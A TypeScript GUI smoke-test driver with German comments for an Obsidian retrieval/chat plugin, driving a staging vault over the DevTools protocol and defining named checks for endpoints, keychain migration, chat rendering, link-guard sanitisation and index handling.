/**
 * GUI-Smoke-Treiber — fährt die Abnahme-Prüfpunkte gegen ein **laufendes** Obsidian
 * statt von Hand.
 *
 * Warum getrackt (CORE-TEST-02 b): dieselbe Lesson wie in `3d-codeblocks/scripts/gui-smoke.ts` —
 * ein Treiber, der nur im Session-Scratchpad liegt, ist beim nächsten Mal weg, und was er
 * einmal gefunden hat, findet niemand wieder.
 *
 * Was er prüft, das Unit-Tests strukturell nicht können: ob ein Icon-Name in Obsidians
 * gebündeltem Lucide überhaupt existiert (ein unbekannter Name rendert **still nichts**),
 * ob die Zeile im echten Flex-Layout so umbricht wie gedacht, und ob ein Klick durch die
 * ganze Kette geht (Speichern → Resolve → Neuzeichnen).
 *
 * ## Wo der Lauf hingehört: Staging-Vault auf einer ZWEITINSTANZ (eigenes Profil, eigener Port)
 *
 * Der Port ist PFLICHT (`--port <n>`, Wert dieses Rezepts: 9399); der Treiber hat keinen Default, damit ein vergessener
 * Port nie die reguläre Instanz (9222) trifft. Die reguläre Instanz wird weder genutzt noch beendet: ein `quit` träfe
 * die Sitzungen anderer, und `app.setting.close()` schließt nur die Ansicht, nicht das Target — ein zweiter Lauf in
 * derselben Sitzung ist nicht sauber (Target-Leichen, `attachTo("settings", …)` wird mehrdeutig). Darum je Messlauf
 * ein frischer Prozess. Die Single-Instance-Sperre hängt am Profil (Dach-AGENTS § Staging-Vaults).
 *
 * Im Arbeits-Vault sind Prüfpunkte STRUKTURELL nicht messbar: dort ist ein echtes llm-lab installiert (der
 * Meldestrecken-Zweig würde dessen Aufzeichnung verunreinigen) und die Endpunkt-Listen tragen je EINE Zeile. Der
 * Staging-Vault `vault-rag` (Fixture `docs/images/fixture/`, Einstellungen mit je ZWEI Zeilen aus
 * `docs/images/fixture/plugin/settings.json`) hat beides nicht — dort läuft der ganze Treiber.
 *
 * ```bash
 * echo "$STAGING_VAULTS_DIR"                                    # muss gesetzt sein (~/.zshenv)
 * npm run build && npm run shots -- --setup                     # Vault aus dem Fixture (Index ist danach weg)
 * UD=/tmp/obs-test-vault-rag; mkdir -p "$UD"
 * lsof -nP -iTCP:9399 -sTCP:LISTEN && echo "Port belegt — anderen nehmen"
 * pgrep -f "user-data-dir=$UD" && echo "Profil belegt — $UD-w19 nehmen"
 * cp ~/Library/Application\ Support/obsidian/obsidian-<version>.asar "$UD"/      # (a) sonst startet die gebündelte, ältere Version
 * # (b)+(c) Restricted Mode und Vertrauensdialog macht `bereiteInstanzVor` im Treiber (nur im Staging-Vault)
 * node -e 'const p=process.env.STAGING_VAULTS_DIR+"/vault-rag";require("fs").writeFileSync(process.argv[1]+"/obsidian.json",JSON.stringify({vaults:{v:{path:p,ts:Date.now(),open:true}}}))' "$UD"
 * /Applications/Obsidian.app/Contents/MacOS/Obsidian --user-data-dir="$UD" --remote-debugging-port=9399 --lang=en-US &
 * # PID merken: beendet wird NUR sie, nie pkill/killall
 * python3 ~/.claude/hooks/obsidian-cdp-lock.py acquire --label vault-rag --intent "GUI-Smoke :9399" --exclusive all --port 9399 --ttl 900
 * npm run shots -- --port 9399 --prepare                        # Index bauen (18 Notizen, Sekunden; braucht den Embedding-Endpunkt)
 * npm run smoke:gui -- --port 9399
 * python3 ~/.claude/hooks/obsidian-cdp-lock.py release
 * ```
 *
 * Der Treiber startet keine Instanz und kennt kein `--launch`; `tools/obsidian-cdp/messlauf.sh` startet sie. Zwischen Start und Smoke baut `shots --prepare` den Index:
 * `VORHER='npm run shots -- --port $PORT --prepare'` (Zwischenschritt des Skripts, Welle 35). Für den Smoke ist das nicht der Weg: `--prepare` braucht das echte Modell und
 * echte Adressen, der Punkt `START_PUNKT` wird dann rot. Der Smoke fährt auf einem Vault aus `fresh-vault` (Index aus dem Schnappschuss, Zeile 1 tot); wer `--launch` uebergibt, bekommt diesen Hinweis.
 *
 * **Stub-Lage (seit Welle 20):** Kein Lauf schickt eine Anfrage an die Fixture-Endpunkte (Ollama `:11434`, LM Studio
 * `:1234`). Bis zum Umschalten sorgt dafür die tote Zeile 1 aus `fresh-vault` (`staging-endpunkte.ts`, geprüft von `START_PUNKT`), danach: Die jeweils erste Zeile beider Listen zeigt auf den zentralen LLM-Stub (`tools/obsidian-cdp/llm-stub.ts`), die
 * zweite bleibt der tote Fixture-Port; im `finally` stehen die Fixture-Listen wieder da (zuletzt, sonst schreibt eine
 * mitten im Lauf gesicherte Liste die Stub-Adressen zurück). Zeilenzustände, Schlüssel, Modell-Weg und gesendete Bodys
 * sind damit messbar. Nicht messbar bleiben, was das ECHTE Embedding-Modell braucht: `search()` und die
 * Selbstfindung (Anfrage-Vektor des Stubs ist der gespeicherte Vektor einer Notiz, sagt nichts über Semantik) — beide
 * „nichts gemessen“. Der Index im Staging-Vault entsteht weiterhin nur mit echtem Embedding-Endpunkt (`shots --prepare`).
 *
 * `--only w15,w16` fährt nur die Schlüsselbund-Sektionen (Welle 15/16): beide laufen gegen eigene Stub-Instanzen
 * und schicken nichts an :1234/:11434. Die Soll-Liste ist dann ihre Teilmenge (Exit 0 bei grün); alle
 * anderen Sektionen laufen nicht und stehen nicht im Nenner. `vorlagen` und `eigenschaften` bringen nur einen Chat-Stub mit,
 * das Plugin bettet daneben Notizen und Vorlagen ein: Für sie gilt die Stub-Lage auch im Teillauf.
 * `--only geraete` stellt den Index eines anderen Geräts im Wegwerf-Vault nach (Datei von Node aus geschrieben, keine Einbettung dafür),
 * `vorlagenwahl` klickt „Anwenden“ gleich nach einem Notizwechsel; für beide gilt die Stub-Lage.
 * `--only meldung` fährt nur Ausfallmeldung und Markieren (eigene Stubs); `vorlagen` wählt die Vorlagen-Befehle.
 * `einstellungsdatei` startet das Plugin sechzehnmal neu, nach einem Neubeginn, ohne Datei und mit `{}` mit seinen Vorgaben,
 * also mit Ollama und LM Studio auf diesem Rechner; die Einbettung ruht dabei.
 *
 * `--vault` ist optional (Default `vault-rag`, der Staging-Vault) und matcht exakt gegen `app.vault.getName()`.
 *
 * ## Bilanz in vier Zuständen (CORE-TEST-19)
 *
 * grün · rot · übersprungen · nichts gemessen; `PUNKTE` ist der Nenner. Hier gibt es keinen „übersprungen“-Fall: der
 * vorgesehene Ort ist der Staging-Vault mit Fixture, und was dort nicht herstellbar ist (zweite Endpunkt-Zeile, Embedding-
 * Endpunkt, Notiz, Auswahl, ein echtes llm-lab oder ein echter Endpoint Manager im Vault) ist „nichts gemessen“ und setzt
 * Exit 1. Abbruch vor oder während der Messung: Exit 2.
 *
 * Der Klick-Prüfpunkt verändert die Endpunkt-Reihenfolge in den Einstellungen. Der Treiber
 * sichert sie vorher und schreibt sie im `finally` zurück — auch nach einem Abbruch mitten
 * im Lauf. Mit `--keep` bleibt die geänderte Reihenfolge stehen.
 *
 * ⚠️ **Der Abschnitt Auto-Heal-Kaskade beschädigt `index.bin` absichtlich** und stellt
 * die Embedding-Endpunkte kurzzeitig tot — anders ist die Verdrahtung nicht zu messen, und
 * genau dort lag der Bug (nicht in der unit-getesteten Entscheidung `planAutoHeal`). Er läuft
 * nur, wenn ein geräte-lokales Backup existiert, parkt die Original-Bytes im Renderer und
 * schreibt sie vor dem Abschnitt zur Einstellungsdatei zurück, spätestens im `finally`. Bleibt selbst das aus, holt die Auto-Heal-Kaskade den
 * Index beim nächsten Start aus demselben Backup — das ist die zweite Absicherung.
 *
 * Die CDP-Brücke liegt seit 2026-08-16 zentral im Dach (`tools/obsidian-cdp/`) und wird
 * importiert, nicht vendored: sie ist plugin-neutral und lief zuvor byte-identisch/inline
 * in mehreren Repos. Fehlt das Dach (fremder Checkout), bricht esbuild beim Auflösen ab —
 * das ist die gewollte Meldung. Was ihr fehlt, wird DORT ergänzt, nicht hier nachgebaut.
 */

import { existsSync, readFileSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import type { AddressInfo } from "node:net";
import { join } from "node:path";
import { cwd } from "node:process";
import { decodeContainer, encodeContainer } from "../src/vendor/kit/index-container";

import { Cdp, attachTo, beimAbbruch, bereiteInstanzVor, clearNotices, notices, istAbgebrochen, entferneFakeManager, fakeManagerAufrufe, installFakeManager, pollUntil, requireVisible, schliesseEinstellungen, FESTE_BEREICHE, oeffneBereich, oeffnePluginEinstellungen, zurUebersicht, klicke, mitAufraeumen } from "../../../tools/obsidian-cdp/cdp.js";
import { EINSTELLUNGSDATEI_PUNKTE, pruefeEinstellungsdatei } from "../../../tools/obsidian-cdp/einstellungsdatei.js";
import { startLlmStub } from "../../../tools/obsidian-cdp/llm-stub.js";
import { gegenprobeErreichbarkeit, gegenprobeFokus, messeDenkblockKopierbar, messeErreichbarkeit, messeFokusErhalt, mitHoehe, zeichneDenkblock, zeichnePflicht, type PflichtOptOutBilanz } from "../../../tools/obsidian-cdp/pflichtpunkte.js";
import { messeFolge, zeichneFolge } from "../../../tools/obsidian-cdp/folge.js";
import { istZerstoerendJs } from "../../../tools/obsidian-cdp/knoepfe.js";
import { createBilanz, parseArgs, runDriver, type Bilanz } from "../../../tools/obsidian-cdp/bilanz.js";
import { requireEigenerBuild } from "../../../tools/obsidian-cdp/vault.js";
import { capture } from "../../../tools/obsidian-cdp/shot.js";
import { lehneLaunchAb } from "../../../tools/obsidian-cdp/zweitinstanz.js";
import { EMBEDDING_PAUSE_KEY } from "../src/vendor/kit-app/vault-retrieval/core/embedding_pause";
import { VAULT_RETRIEVAL_STRINGS_EN as EN, VAULT_RETRIEVAL_STRINGS_DE as DE } from "../src/vendor/kit-app/vault-retrieval/strings";
import { LLM_CONNECTION_STRINGS_EN, LLM_CONNECTION_STRINGS_DE } from "../src/vendor/kit-obsidian/llm-connection-strings";
import { CHAT_WINDOW_STRINGS_EN, CHAT_WINDOW_STRINGS_DE } from "../src/vendor/kit-obsidian/chat-window-strings";
import { errorMessage } from "../src/vendor/kit/error-message";
import { echteAdressen, type StagingSettings } from "./staging-endpunkte";

/** Neu im Chat-Fenster (Kit 0.73.0/0.74.0), als Funktionsausdruck für `evaluate`: Neu ist bei leerem Gespräch und im Lauf gesperrt (ein blinder Klick liefe ins Leere), und
 *  bei Aufbewahrung 0 — die Vorgabe dieses Plugins — fragt es zurück. Darum: läuft eine Antwort (Senden-Knopf trägt `mod-warning`), erst anhalten; dann Neu klicken, wenn es
 *  frei ist; dann die Rückfrage bestätigen (Dialog über `.modal-button-container`, der zerstörende Knopf laut `knoepfe.ts` der Brücke (`mod-destructive` ab Obsidian 1.13, davor `mod-warning`), sonst der letzte). Gibt zurück, ob ein Klick stattfand. */
const NEU_JS = `(async () => {
  const wait = (ms) => new Promise((r) => setTimeout(r, ms));
  const send = document.querySelector(".okit-chat-send");
  if (send && send.classList.contains("mod-warning")) { send.click(); await wait(300); }
  const b = document.querySelector(".okit-chat-new");
  if (!b || b.disabled) return false;
  b.click();
  await wait(250);
  const knoepfe = [...document.querySelectorAll(".modal-container .modal-button-container button")];
  if (knoepfe.length > 0) { (knoepfe.find((k) => ${istZerstoerendJs("k")}) ?? knoepfe[knoepfe.length - 1]).click(); await wait(250); }
  return true;
})`;

const PLUGIN_ID = "vault-retrieval";
/** Name des Staging-Vaults (= Repo-Verzeichnis, verglichen mit `app.vault.getName()`); `manifest.id` weicht ab. */
const STAGING_VAULT = "vault-rag";
/** Muss zu `setIcon(...)` in `buildEndpointList` passen. */
const PRIORITY_ICON = "arrow-up-to-line";
const FALLBACK_ICON = "chevrons-up";
/** Die Pruefpunkte des llm-lab-Zweigs — namentlich, damit ein Skip des ganzen Zweigs JEDEN
 *  davon in die Bilanz traegt. Muss zu den `record(...)`-Namen im `else` von `if (labReal)`
 *  passen; die Zaehlung 2026-09-03: sechs (die Task nannte 15 — das war ein grep ueber
 *  `record(` inklusive Definition und Kommentare, nicht ueber Aufrufe). */
/** Frist fuer EINE Chat-Antwort ueber die Oberflaeche. Nicht 180 s: ein denkendes 27B-Modell
 *  brauchte bei WARMEM Endpunkt 218 s fuer „Antworte mit genau einem Wort: Hallo." (1.191
 *  Reasoning-Tokens, gemessen 2026-09-03 per curl) — der Punkt war rot, waehrend der zweite Chat
 *  desselben Laufs durchlief. Das Fixture setzt `suppressThinking`, damit der Normalfall in
 *  Sekunden liegt; die Frist deckt den Fall, dass ein Modell trotzdem denkt. */
const CHAT_FRIST_MS = 360_000;
/** Die Pruefpunkte des Integrator-Abschnitts — namentlich, damit ein Skip des Zweigs JEDEN in die
 *  Bilanz traegt (dieselbe Regel wie LAB_PRUEFPUNKTE). */
const INTEGRATOR_PRUEFPUNKTE = [
  "Tab „Integrator“ steht in der Leiste, vor „Umformatieren“",
  "Kommando-Pfad erzeugt einen Vorschlag für die Fixture-Notiz",
  "Annehmen im Panel schreibt den Abschnitt mit dem Wikilink in die Datei",
  "Zweites Anwenden desselben Ziels lässt die Datei byte-identisch",
  "Abgelehntes Ziel kommt beim Neuberechnen nicht wieder",
  "Frontmatter-Modus: related: [] wird zur Blockliste, Rest byte-identisch",
  "Zweiter Klick auf Annehmen derselben Karte gilt nicht als veraltet (Hash nach eigenem Schreiben nachgezogen)",
  "Hotkey-Commands: nächsten Vorschlag ablehnen und annehmen (aktive Notiz zuerst)",
];
/** Liest eine `<NAME> = <Zahl>`-Konstante aus einer Quelldatei; null, wenn Datei oder Konstante fehlt. */
function readConstant(file: string, name: string): number | null {
  if (!existsSync(file)) return null;
  const m = new RegExp(`${name}\\s*=\\s*(\\d+)`).exec(readFileSync(file, "utf8"));
  return m ? Number(m[1]) : null;
}
const CLIENT_LAB_FILE = join(cwd(), "src/vendor/kit-obsidian/lab-client.ts");
const REAL_LAB_FILE = join(cwd(), "../llm-lab/src/vendor/kit-obsidian/lab-client.ts"); // seit dem Umzug von llm-lab ins Kit steht die Zahl in dessen vendortem lab-client

const LAB_PRUEFPUNKTE = [
  "Der Lab-Client spricht dieselbe apiVersion wie das echte llm-lab",
  "Ein Chat über die Oberfläche meldet sich beim Lab",
  "Die Chat-Zeile trägt ttftMs und latencyMs",
  "Die Chat-Zeile trägt eine turnId (apiVersion 4)",
  "Die Chat-Zeile trägt die Kontext-Pfade, die das Panel zeigt",
  "Reformat meldet sich mit der Transform-ID im feature",
  "Die Reformat-Vorschau ist nach dem Verwerfen geschlossen",
  "Ohne Lab läuft der Chat vollständig durch und meldet nichts",
];

/** Gilt für jeden Lauf, auch für `--only`: ein Fehler hier fällt sonst nur im Protokoll von Ollama auf. */
const START_PUNKT = "Start: solange der Treiber noch nicht auf den Stub umgeschaltet hat, zeigt keine Endpunkt-Zeile auf eine echte oder antwortende Adresse";
/** Namen der Punkte, die im Ablauf an mehreren Stellen vorkommen — auf Modulebene, damit `PUNKTE` sie enthält. */
/** 1, sobald das Integrator-Panel keine Aktion mehr ausführt. Ein Annehmen wartet bis zu 3 s darauf, dass Obsidian den Editor speichert; solange sind die Knöpfe gesperrt. */
const PANEL_FREI = `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}].integratorPanel?.pending ? null : 1;`;

/** Das Aufräumen der Stub-Lage VOR dem Zurückstellen der Fixture-Listen (Renderer-Ausdruck): Pause setzen, Pending-Queue und
 *  Debounce-Timer leeren, laufende Einbettung abwarten. Der Punkt „Stub-Lage-Hygiene“ prüft genau diesen Ausdruck gegen einen zweiten
 *  Stub als „echten“ Endpunkt. */
const STUB_LAGE_SCHUTZ = `
  const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
  p.setEmbeddingPaused(true);
  await p.pendingQueue.clear();
  p.embedAfterQuiet?.cancel();
  const t0 = Date.now();
  while (p.embeddingProgress.isEmbedding && Date.now() - t0 < 10000) await new Promise(r => setTimeout(r, 200));`;
const PAUSE_PUNKTE = [
  "Pause: der Befehl blendet die Statusleiste mit ⏸ ein (auch bei showStatusBar aus), sie ist ein Knopf (aria-pressed)",
  "Pause: der Such-Tab zeigt den Empty-State mit genau einem CTA, nicht „nicht erreichbar“",
  "Pause: Suche und Tippen im Chat schicken KEINE Embedding-Anfrage (Zähler unverändert)",
  "Pause: eine Änderung an einer Notiz wartet in der Queue (pendingNotes steigt) und der Zähler bleibt stehen",
  "Fortsetzen: pendingNotes fällt auf 0, und der Zähler steigt (Gegenprobe zu „0 Anfragen“)",
  "Stub-Lage-Hygiene: nach dem Aufräumen erreicht eine ausstehende Änderung einen „echten“ Endpunkt nicht (Gegenprobe ohne Aufräumen: sie erreicht ihn)",
];
const REFORMAT_PRESET_PUNKT = "Umformatieren: eine eigene Funktion (Titel + Anweisung) erscheint als Knopf in der Leiste und verschwindet beim Löschen";
const EMBED_ZAEHLER_PUNKT = "Embedding-Zähler: eine Suche über die Plugin-API steht unter „api“, der Befehl zeigt die Zählung";
const HEAL_ALT_PUNKT = "Heilung: ein Backup über 7 Tage ohne erreichten Endpunkt wird nicht zurückgeschrieben (Schreibschutz bleibt, Notice nennt den Grund)";
/** Pflichtpunkte aus Skill `gui-smoke-setup` §3a (Welle 24) am Chat-Tab, dem einzigen Panel mit Tipp-Feld und wachsendem Ausgabebereich. */
const PFLICHT_PUNKTE = {
  fokus: "Pflicht Chat: Tippen im Eingabefeld überlebt einen Anstrich (laufender Strom)",
  fokusGegen: "Pflicht Chat: Gegenprobe — ein blur im Anstrich macht die Fokusmessung rot",
  erreichbar: "Pflicht Chat: jedes Bedienelement ist erreichbar (natürliche Höhe)",
  erreichbarKurz: "Pflicht Chat: jedes Bedienelement ist erreichbar (kurzes Panel, 420 px)",
  erreichbarGegen: "Pflicht Chat: Gegenprobe — wächst der Nachrichtenbereich, statt zu rollen, wird die Eingabezeile unerreichbar",
} as const;
const CHAT_GEMMA_PUNKT = "Chat: Gemma 4 ohne Öffner — der Denktext steht im Denkblock, nicht in der Antwort";
const CHAT_MD_PUNKT = "Chat: eine fertige Antwort erscheint als Markdown (Liste, Fettung), Fernbild bleibt draußen, die Frage bleibt Text";
/** Linkschutz-Härtung (code-kit 0.68.0 `link-guard`, obsidian-kit 0.88.0 `dom-guard`, Welle 34). Modelltext erreicht den Wächter im Betrieb nie: `neutralizeModelMarkdown` maskiert `<` vor dem Parser. Gemessen wird deshalb das Netz selbst, am echten Fenster. */
const LINKSCHUTZ_PUNKT = "Linkschutz-Härtung: rohes HTML im beobachteten Bereich des Chats verliert <form>, formaction, on*-Attribute und ping, der https-Link bleibt; Gegenprobe: dasselbe HTML außerhalb behält alle Marker";
/** Chat-Fenster und Modellzeilen (Welle 26, obsidian-kit 0.67.1): am echten Fenster gemessen, nicht am Fake-DOM. `links` ist ein BEKANNTER Befund (Kit-Task Welle 27:
 *  Linkschutz in Modellantworten): das Kit-Fenster kappt in Links keine Skript-Schemata, und das Plugin hatte bis 0.45.0 denselben Zustand (dieselbe Kette, kein eigener Filter). */
const W26_PUNKTE = {
  md: "Chat: Markdown erscheint schon im Lauf — der geschlossene Abschnitt ist gerendert, kein Rohtext von **",
  chips: "Chat: der Auto-Kontext zeigt beim Tippen Chips (das input-Ereignis erreicht das Fenster)",
  quelle: "Chat: ein Quellen-Chip unter der Antwort öffnet die Notiz",
  links: "Chat: Links mit javascript:, data:, file:, obsidian: und app: erscheinen nicht als klickbarer Link (Linkschutz des Kits, Standard)",
  modellChat: "Chat: die Modellzeile wechselt das Modell, und die nächste Anfrage trägt es",
  sperreChat: "Chat: die Modellzeile ist während des Laufs gesperrt und danach frei",
  modellSa: "Smart Apply: die Modellzeile wechselt das Modell der Funktion, „Automatisch“ stellt es zurück",
  sperreSa: "Smart Apply: die Modellzeile ist während des Laufs gesperrt",
  escape: "Chat: Escape bricht den laufenden Strom ab (Zustandszeile, Hinweis, Verbindung geschlossen)",
  eingabe: "Chat: die Eingabe steht auf Wunsch oben und unten (Einstellung, neuer Hub)",
} as const;
/** Welle 29 (Kit 0.74.0): Aufbau der Chat-Zeile und der Verlauf vergangener Chats. */
const W29_PUNKTE = {
  ort: "Chat: die Modellzeile steht als direktes Kind im Composer (nicht im Kopf, nicht im Einschub), der Wrapper okit-chat-buttons ist weg",
  knopf: "Chat: der Verlauf-Knopf ist bei Aufbewahrung 0 ausgeblendet, sichtbar darüber und folgt einer Änderung ohne Neuaufbau",
  neuFragt: "Chat: Neu fragt bei Aufbewahrung 0 zurück; Abbrechen lässt das Gespräch stehen, Bestätigen leert es",
  neuLegtAb: "Chat: mit Aufbewahrung über 0 legt Neu das Gespräch als .json im Ordner ab und leert ohne Rückfrage",
  befehle: "Chat: die Befehle „Start new chat“ und „Open past chats…“ gibt es nur bei offener Ansicht",
} as const;
const MCP_TOKEN_PUNKT = "MCP-Token liegt im Schlüsselbund, nie in data.json (Erzeugen, Neu erzeugen, Speichern)";
const MGR_INDEX_PUNKT = "Manager da: passt das Standardmodell nicht zum Index, nimmt die Anbindung den Endpunkt mit Index-Modell; eine ausdrückliche Wahl bleibt unberührt";
const MGR_PUNKTE = [
  "Manager da: Chat-Endpunkt und Standardmodell kommen vom Manager, der Schlüssel bleibt im Speicher",
  "Manager da: die Nutzerwahl (chatChoice.model) schlägt Standardmodell und config.model",
  "Manager da: ein Embedding-Endpunkt mit fremdem Modell wird nicht aktiv markiert (Modell-Guard)",
  "Manager da: die Einstellungen zeigen den Manager-Baustein statt der lokalen Listen",
  "Manager weg: beide Rollen fallen auf die lokale Liste zurück",
  "Der Manager-Weg schreibt weder Schlüssel noch Manager-Modell in data.json",
  "Manager kommt bei offenem Einstellungs-Fenster: beim Zurückwechseln auf den Tab erscheint der Baustein (und verschwindet wieder)",
];

const W15_PUNKTE = [
  "Schlüsselbund: nach dem ersten Auflösen steht kein apiKey mehr in data.json, die Zeile trägt secretId",
  "Schlüsselbund: nach ZWEI Neustarts (Plugin neu geladen) trägt die Zeile weiter secretId und der Schlüssel löst auf",
  "Schlüsselbund: der Bearer erreicht den Endpunkt",
  "Schwärzung: das Modell sieht einen Platzhalter statt des Tokens, der Aufrufer bekommt das Original zurück",
  "Neutralisierung: eine Antwort mit Bild-URL und Platzhalter erzeugt in der Chat-Oberfläche kein img-Element",
  "onResolved: eine Auflösung, die das Kit selbst anstößt, erreicht die Plugin-Zeilen im offenen Tab (Gegenprobe: eine gemerkte nicht)",
];

const W16_PUNKTE = [
  "Schlüsselbund (Embedding): nach dem Plugin-Start steht in data.json bei BEIDEN Listen kein apiKey, beide Zeilen tragen secretId",
  "Schlüsselbund (Embedding): nach ZWEI Neustarts trägt die Zeile weiter secretId und der Embedder hält den Schlüssel",
  "Schlüsselbund (Embedding): der Bearer erreicht die Probe UND embed",
  "Gegenprobe: ein Client aus der nicht hydrierten Zeile sendet keinen Bearer (der Punkt davor kann also rot werden)",
  "Schlüsselbund (Embedding) mit installiertem Manager: die Migration läuft beim Laden trotzdem",
];

/** Stream-Bereiche (Welle 20): die Folge-Regel (Kit `buildStreamArea`, `followTail`) und der Denkblock im Strom. Smart Apply
 *  scrollt im Bereich selbst (Höhe auf 220 px begrenzt), das Umformulieren-Modal über `contentEl`; das Modal zeigt kein
 *  Reasoning (`stream` kennt nur `onToken`), dort ist „Denkblock live“ in dieser Lage nicht anwendbar. */
const STREAM_PUNKTE = {
  saKontrolle: "Smart Apply: der Stream-Bereich folgt dem Strom ohne Störung (Kontrolle)",
  saFolge: "Smart Apply: Hochscrollen mitten im Strom wird respektiert (Folge-Regel)",
  saWieder: "Smart Apply: steht der Nutzer wieder unten, folgt der Bereich dem Strom wieder (Wiederaufnahme)",
  saDenk: "Smart Apply: der Denkblock ist während des Stroms sichtbar und wächst (Denkblock live)",
  saKopie: "Smart Apply: der Denkblock lässt sich kopieren (Kopier-Knopf, Zwischenablage trägt den Denktext)",
  saKopieGegen: "Smart Apply: Gegenprobe — lehnt die Zwischenablage ab, quittiert der Kopier-Knopf nicht",
  rfKontrolle: "Umformulieren: der Ergebnisbereich folgt dem Strom ohne Störung (Kontrolle)",
  rfFolge: "Umformulieren: Hochscrollen mitten im Strom wird respektiert (Folge-Regel)",
  rfWieder: "Umformulieren: steht der Nutzer wieder unten, folgt der Ergebnisbereich dem Strom wieder (Wiederaufnahme)",
  rfDenk: "Umformulieren: der Denkblock ist während des Stroms sichtbar und wächst (Denkblock live)",
  saAbsatz: "Smart Apply: der Stream-Bereich folgt auch bei absatzgroßen Stücken (Kontrolle)",
  rfAbsatz: "Umformulieren: der Ergebnisbereich folgt auch bei absatzgroßen Stücken (Kontrolle)",
} as const;

/** Welle 27 (V2): der Reload-Wächter und die Warteliste (seit Welle 50 je Gerät). Alle vier laufen am Drain der Stub-Lage; die Zwischenstände von
 *  `reindexAll` (alle 250 Notizen) erzeugt das Fixture mit 20 Notizen nicht, dieser Punkt bleibt darum „nichts gemessen“. */
/** Welle 50, obsidian-kit 0.170.0: Umbenennen in der Ruhezeit, Heilung eines als beschädigt geltenden Index (Vorlage der Linie b-rag-6). */
const W50_PUNKTE = {
  umbenannt: "Umbenennen, während eine Änderung wartet: Die Zeile unter dem neuen Pfad trägt den Stand der Datei",
  heilt: "Index gilt als beschädigt, und nur eine abgelehnte Notiz wartet: Der nächste Takt hebt die Meldung auf",
  heiltKontrolle: "Kontrolle: Gilt der Index als heil, schreibt derselbe Takt nichts",
} as const;

const W27_PUNKTE = {
  modellJeFunktion: "Einstellungen: „Modell je Funktion“ steht zugeklappt unter Verbindung und hat je eine Zeile für Smart Apply und Umformatieren",
  reloadEigen: "Index-Reload: nach einem eigenen Drain-Persist lädt maybeReload den Index nicht neu",
  reloadLauf: "Index-Reload: während ein eigener Drain läuft und schreibt, lädt maybeReload nicht neu",
  reloadFremd: "Index-Reload: eine fremde Änderung von index.bin lädt genau einmal neu (Gegenprobe)",
  pendingLeer: "Die Warteliste dieses Geräts ist nach einem erfolgreichen Drain leer und liegt im Plugin-Ordner; im Index-Ordner ändert sich keine pending.json",
  reloadZwischenstand: "Index-Reload: die Zwischenstände eines laufenden Voll-Reindex lösen keinen Reload aus",
  linkEinstellung: "Einstellungen: die Gruppe „Links and images in answers“ hat zwei Schalter, beide aus, und ein Umlegen schreibt die Einstellung (und zurück)",
  stempelNull: "Index-Zustand: ein vollständig gestempelter Index zeigt keine Stempel-Lücke (Nullfall)",
  stempelPositiv: "Index-Zustand: drei Zeilen ohne Stempel stehen als „3 of 20“ mit dem Satz zur Folge in der Zeile (Positivfall)",
  reformatZeile: "Umformatieren: die Modellzeile wechselt das Chat-Modell (dieselbe Verbindung), im Chat-Tab steht dasselbe, „Automatisch“ stellt es zurück",
  stempelNeusaeen: "Stempel: nach dem Neusäen des LiveIndexer (resolveAndReconnectEmbedder) und einer Notiz-Änderung stehen auf der Platte noch alle echten Stempel",
  stempelLive: "Index-Zustand: nach einer Live-Änderung einer dieser Notizen sinkt die Zahl auf 2, ohne dass der Index neu geladen wird",
} as const;

/** Welle 28 (code-kit 0.37.6): der Abbruch eines Voll-Reindex. Die Gruppengrenze (`EMBED_BATCH` = 32 Chunks) erreicht das Fixture mit 29 Chunks
 *  nicht; der Treiber ergänzt deshalb im Renderer Pfade (`vaultMarkdownPaths` und `adapter.read` umhüllt), legt aber keine Datei im Vault an
 *  außer der einen Notiz, die „während des Laufs“ entsteht. */
const W28_PUNKTE = {
  abbruchLive: "Abbruch des Voll-Reindex: eine währenddessen angelegte Notiz steht danach im Index und in index.bin",
  abbruchModell: "Abbruch des Voll-Reindex unter fremdem Modell auf der Platte: index.bin bleibt Byte für Byte gleich",
} as const;

/** Wo öffnet der Hub (Welle 30)? Am Desktop in der rechten Seitenleiste, ein zweites Öffnen nimmt denselben Hub. Der Handy-Weg (Tab im Hauptbereich, ein Hub in der Schublade zieht um) braucht die Mobil-Emulation, die Obsidian neu lädt: er ist in `npm run chat-layout` gemessen (Elternkette des Wirts), nicht hier. */
const HUB_ORT_PUNKT = "Hub-Ort: am Desktop öffnet der Hub in der rechten Seitenleiste, ein zweites Öffnen nimmt denselben Hub";

/** Hub-Zustand (Welle 33, Task „Hub-Zustand geht beim Schließen des Blatts verloren“): der Chat-Verlauf steht nach dem Schließen des Blatts und erneutem Öffnen im neuen Blatt wieder da. */
const HUB_ZUSTAND_PUNKT = "Hub-Zustand: der Chat-Verlauf steht nach dem Schließen des Blatts und erneutem Öffnen im neuen Blatt wieder da";

/** Such-Zustand (Welle 34, Task „Suchtext und Trefferliste überleben das Schließen des Blatts nicht“): der Suchtext und das Ergebnis dazu stehen nach dem Schließen des Blatts und erneutem Öffnen wieder da. */
/** Smart-Apply-Tausch (Welle 34, Task „Smart Apply schreibt eine Nutzernotiz mit adapter.write …“): der Tausch läuft über vault.process oder den offenen Editor, prüft den Stand beim Schreiben und lässt getippten, noch ungespeicherten Text stehen. */
const TAUSCH_PUNKT = "Smart-Apply-Tausch: tauscht nur den erwarteten Stand, lässt ungespeichertes Tippen im Editor stehen und steht danach auf der Platte";
const DIAGNOSE_TITEL_PUNKT = "Diagnose-Titel der Statusanzeige ist englisch, wenn die Oberfläche englisch ist";
const SUCH_ZUSTAND_PUNKT = "Such-Zustand: der Suchtext und das Ergebnis stehen nach dem Schließen des Blatts und erneutem Öffnen wieder da";

/** Neu säen (Welle 33, Task „Neu säen ohne Änderung …“): eine Auflösung der Embedding-Verbindung ohne Modellwechsel ersetzt den LiveIndexer nicht; ein Modellwechsel tut es (Gegenprobe). */
const NEU_SAEEN_PUNKT = "Neu säen: zweimal auflösen ohne Modellwechsel lässt den Indexer, ein Modellwechsel ersetzt ihn";

/** Tote Zeilen (Welle 33, Task „Tote Zeilen im Index aufräumen“): eine Zeile ohne Datei wird erst nach der Frist (24 h, Uhr über den Speicher des Geräts gestellt) entfernt; lebende Zeilen und eine frisch beobachtete tote bleiben. */
const TOTE_ZEILEN_PUNKT = "Tote Zeilen: eine Zeile ohne Datei verschwindet nach der Frist aus index.bin, lebende und frisch beobachtete bleiben";

